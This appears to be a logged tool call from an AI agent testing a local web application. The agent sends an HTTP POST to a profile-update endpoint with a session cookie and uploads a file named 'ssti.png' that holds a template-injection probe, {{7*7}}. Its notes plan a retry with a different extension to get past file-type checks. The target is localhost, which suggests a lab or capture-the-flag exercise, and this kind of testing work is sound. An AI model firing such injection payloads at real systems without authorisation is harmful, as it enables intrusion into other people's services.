# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, if 302 = upload success; then check profile for new filename and include it; if 400/415 = file type rejected, try with .png extension","directly_call_identifier":"upload_to_update_profile_endpoint","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"name\"\n\ntest\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"lastname\"\n\ntest\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"email\"\n\ntest@test.com\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"loan_amount\"\n\n100\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"loan_term_months\"\n\n12\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"monthly_payment\"\n\n10\n------WebKitFormBoundary7MA4YWxkTrZu0gW\nContent-Disposition: form-data; name=\"image_profile\"; filename=\"ssti.png\"\nContent-Type: image/png\n\n{{7*7}}\n------WebKitFormBoundary7MA4YWxkTrZu0gW--","headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs\nContent-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW","https":"auto","method":"POST","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32792/update_profile"}}
```

